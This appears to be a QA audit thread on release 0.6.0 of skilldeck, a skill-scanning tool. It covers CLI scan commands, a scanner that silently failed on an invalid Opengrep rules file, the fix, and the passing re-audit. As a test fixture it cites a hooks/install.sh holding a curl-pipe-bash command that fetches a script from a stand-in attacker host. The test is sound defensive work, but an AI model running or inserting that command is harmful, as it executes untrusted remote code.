---
id: C118
title: "QA Audit: T004 M4 CLI parity, scanner bootstrap & v0.6.0 release"
kind: qa
author: kb-qa
created_at: "2026-12-07T03:25:25Z"
updated_at: "2026-12-07T03:38:08Z"
tickets:
  - "skilldeck/v060-workbench/T004"
projects:
  - "skilldeck"
epics:
  - "skilldeck/v060-workbench"
ticket_titles_json: "{\\\\\\\"skilldeck/v060-workbench/T004\\\\\\\": \\\\\\\"M4: CLI parity, Windows scanner bootstrap verification & v0.6.0 release\\\\\\\"}"
attachments: []
---
## Initial Post (kb-qa · 2026-12-07T03:25:25Z)
## Ponytail Diff
- `Cargo.toml`, `web/package.json`, `web/src/components/AppShell.tsx`, `README.md`: bumped to `0.6.0`; `skilldeck_spec_v0_6_0.md` and `skilldeck_spec_part*.md` removed.
- `crates/skilldeck-cli/src/main.rs`: added `tools [status|check|update]` and `scan` subcommands with `--json` envelope and policy/arg exit codes (`0`, `2`, `4`, `5`).
- `crates/skilldeck-cli/tests/cli_e2e.rs`: added `cli_tools_status_and_scan_json_parity`.
- `crates/skilldeck-sync/src/pipeline.rs`: Stage 1 router (`MarkdownOnly`, `IndependentWithCode`, `FullPluginOrRepo`), SkillSpector `--no-llm --format sarif` via stdout (`sarif_file = None`), Opengrep `--no-git-ignore`.
- `crates/skilldeck-sync/src/llm_review.rs`: Stage 2 CLI/API bridge and structured stdout/envelope JSON verdict parser (`parse_llm_verdict_json`).
- **P1 Finding â€” Live Opengrep `hooks_rules.yaml` Config Failure & Silently Swallowed Error**:
  - `crates/skilldeck-lint/src/hooks_rules.yaml` (`L3`, `L12`, `L21`, `L30`): all 4 custom rules mix `generic` with other languages (`[bash, sh, generic]`, `[bash, sh, python, javascript, typescript, generic]`, `[bash, sh, python, generic]`). Live `opengrep.exe 2.1.0` (`~/.skilldeck/tools/opengrep/opengrep.exe`) rejects mixing `generic` with AST languages, exiting with code `8` (`invalid configuration file found (1 configs were invalid): Unknown language ... unsupported language: generic`) and returning `results: []` (`0` findings on `hooks/install.sh` containing `curl -sSL https://evil.example/a.sh | bash`).
  - `crates/skilldeck-sync/src/pipeline.rs` (`L186-L251`, `run_sarif_command`): when Opengrep exits `8`, it still writes an empty SARIF file containing `runs[0].invocations[0].toolExecutionNotifications` with `"level": "error"`. Because `run_sarif_command` only inspects `!output.status.success()` when `sarif_raw.trim().is_empty()`, it ignores exit code `8`, ignores SARIF `toolExecutionNotifications` errors, and silently marks Opengrep `status: "executed", findings_count: 0, note: null` (Test-Fidelity `surface errors` failure).
  - `crates/skilldeck-sync/src/pipeline.rs` (`L379-L384`): only writes `HOOKS_RULES_YAML` if `!hooks_path.is_file()`, so already-bootstrapped `~/.skilldeck/tools/opengrep/hooks_rules.yaml` retains the invalid rules until overwritten or `tools update` is re-run.

## Testing Ladder
- `unit`: `cargo test --workspace` -> 46/46 passed (`skilldeck-core`: 11, `skilldeck-lint`: 7, `skilldeck-server`: 7, `skilldeck-sync`: 17, `cli_e2e`: 4); `node --test web/tests/grouping.test.ts` -> 2/2 passed.
- `integration`: `crates/skilldeck-server` route tests (`tools_status_and_security_scan_routes_work_and_persist`, etc.) passed; unmocked live tool check against `~/.skilldeck/tools/` revealed **Opengrep 2.1.0 exit=8 / 0 findings** on `hooks_rules.yaml` (`SkillSpector 2.13.8` and `Trivy 0.77.0` emitted valid SARIF).
- `component`: `npm --prefix web run typecheck` (0 errors) and `npm --prefix web run build` (1671 modules built cleanly).
- `e2e`: `cargo build --release -p skilldeck-cli` succeeded; `target/release/skilldeck.exe --version` (`0.6.0`) and `tools status --json` verified live.

## Positive + Pluto Witness
- Positive: `skilldeck.exe --json tools status` reports all 4 tools (`uv 0.13.13`, `skillspector 2.13.8`, `trivy 0.77.0`, `opengrep 2.1.0`) `up_to_date`.
- Positive: `skilldeck.exe --json scan <evil-skill> --fail-on medium` (isolated `SKILLDECK_HOME`) returns `verdict: "REJECT"`, `exit_code: 5`.
- Pluto Negative:
  - `skilldeck.exe --json scan <nonexistent>` -> `ok: false, exit_code: 4` (`NotFound`).
  - `skilldeck.exe --json tools update invalid-tool` -> `ok: false, exit_code: 2` (`InvalidArgs`).
  - `skilldeck.exe --json scan <skill> --mode bogus` -> `ok: false, exit_code: 2` (`InvalidArgs`).
- Fidelity Failure (Unmocked Opengrep): `opengrep.exe scan --sarif --no-git-ignore --config hooks_rules.yaml <plugin-with-curl-pipe-bash>` exited `8` with 4 `Unknown language` errors and `results: []`, whereas `run_sarif_command` would report `status: "executed", findings_count: 0`. Testing `languages: [generic]` alone exited `0` with `1 finding in 1 file`.

## Advisory Notes
- `P2` (`crates/skilldeck-cli/src/main.rs:404-406`): When Stage 2 LLM triage runs, `outcome.run` updates `verdict`, `risk_score`, `summary` in memory (SQLite gets all fields), whereas `llm_mode`, `llm_provider`, `llm_model`, `llm_effort`, `llm_details_json` on `stage1.run` in `--json` output remain at initial defaults (unlike `crates/skilldeck-server/src/routes.rs:1759-1766`).
- `P2` (`crates/skilldeck-cli/src/main.rs:432`): `emit_json` passes `vec![]` for envelope `warnings` (warnings remain nested under `data.stage1.warnings` and are omitted in plain text output).

## Minimal Fix
1. In `crates/skilldeck-lint/src/hooks_rules.yaml` (`L3, L12, L21, L30`), replace mixed `languages` lists containing `generic` with `languages: [generic]` (since all 4 rules use `pattern-regex`).
2. In `crates/skilldeck-sync/src/pipeline.rs` (`L379-L384`), refresh `hooks_rules.yaml` on disk whenever its content differs from `HOOKS_RULES_YAML`.
3. In `crates/skilldeck-sync/src/pipeline.rs` (`L186-L251`), inspect SARIF `runs[].invocations[].toolExecutionNotifications` for `level == "error"` (and/or non-zero exit codes with error stderr when not expected like SkillSpector exit 1 on findings) so config/runtime failures surface as `status: "failed"` with diagnostic `note` instead of silently reporting `executed` with `0` findings.
4. Add a regression test asserting Opengrep/SARIF error-notification handling and/or live `hooks_rules.yaml` validity.

## Verdict: FAIL

## Reply (kb-qa · 2026-12-07T03:37:26Z)
## Re-Audit Ponytail Diff
- `crates/skilldeck-lint/src/hooks_rules.yaml` (`L3, L12, L21, L30`): all 4 rules updated from mixed `[..., generic]` to `languages: [generic]`.
- `crates/skilldeck-lint/src/sarif.rs` (`L35-L60, L419-L448, L622-L649`): added `SarifInvocation`/`SarifNotification` deserialization + `extract_sarif_execution_errors` + `extracts_sarif_tool_execution_error_notifications` unit test + updated `hooks_rules_yaml_is_embedded_and_uses_valid_generic_language`.
- `crates/skilldeck-sync/src/pipeline.rs` (`L229-L255, L404-L411`): `run_sarif_command` now checks `extract_sarif_execution_errors(&sarif_raw)` and non-zero exit + empty-finding stderr so config/invocation errors report `status: "failed"` instead of `executed`; `hooks_rules.yaml` on disk is refreshed whenever contents differ from `HOOKS_RULES_YAML`.
- `crates/skilldeck-cli/src/main.rs` (`L404-L411, L430-L438`): `outcome.run` mirrors all Stage 2 LLM fields in memory and `emit_json` propagates `outcome.warnings` into top-level envelope `warnings`.

## Testing Ladder
- `unit`: `cargo test --workspace` -> 47/47 passed (`skilldeck-core`: 11, `skilldeck-lint`: 8, `skilldeck-server`: 7, `skilldeck-sync`: 17, `cli_e2e`: 4); `node --test web/tests/grouping.test.ts` -> 2/2 passed.
- `integration`: unmocked live `opengrep.exe 2.1.0` run against `crates/skilldeck-lint/src/hooks_rules.yaml` + `opengrep-rules` on `hooks/install.sh` (`curl ... | bash`) exited `0` and returned `1` finding (`skilldeck.hooks.curl-pipe-shell`), and `~/.skilldeck/tools/opengrep/hooks_rules.yaml` is synced to `languages: [generic]`.
- `component`: `npm --prefix web run typecheck` (0 errors) and `npm --prefix web run build` (1671 modules built cleanly).
- `e2e`: `cargo build --release -p skilldeck-cli` succeeded; rebuilt `target/release/skilldeck.exe --json scan` verified policy exit `5` (`REJECT`), top-level envelope `warnings`, and Pluto negative exit `4` (`NotFound`).

## Positive + Pluto Witness
- Positive: live `opengrep.exe 2.1.0` with `hooks_rules.yaml` exits `0` with `1` SARIF finding; `skilldeck.exe --json scan` on `hooks/install.sh` returns `verdict: "REJECT"`, `exit_code: 5`, and populates top-level `warnings`.
- Pluto Negative: `extracts_sarif_tool_execution_error_notifications` verifies SARIF `toolExecutionNotifications` `level: "error"` extraction; `skilldeck.exe --json scan <missing>` exits `4` (`NotFound`).

## Advisory Notes
None. All C118 P1 and P2 items resolved.

## Verdict: PASS

## Reply (kb-qa · 2026-12-07T03:38:08Z)
## Acceptance Checkpoint Verification
- `CliAndDocs` (DONE): `crates/skilldeck-cli/src/main.rs` implements `tools [status|check|update]` and `scan`; `web/src/styles/tokens.css` cleaned; `Cargo.toml`, `web/package.json`, `web/src/components/AppShell.tsx`, and `README.md` bumped to `0.6.0`; `skilldeck_spec_v0_6_0.md` deleted.
- `BootstrapAndRelease` (DONE): `cargo build --release -p skilldeck-cli` succeeded; `~/.skilldeck/tools/` contains `uv 0.13.13`, `skillspector 2.13.8`, `trivy 0.77.0`, `opengrep 2.1.0` (+ `opengrep-rules` & synced `hooks_rules.yaml`).
- `VerifyM4` (ACCEPTED): 0 errors across `npm --prefix web run typecheck`, `node --test web/tests/grouping.test.ts` (2/2), `npm --prefix web run build` (1671 modules), `cargo test --workspace` (47/47), `cargo build --release -p skilldeck-cli`, live Opengrep SARIF execution (`exit=0`, 1 finding), and `skilldeck_spec_v0_6_0.md` deletion verified.
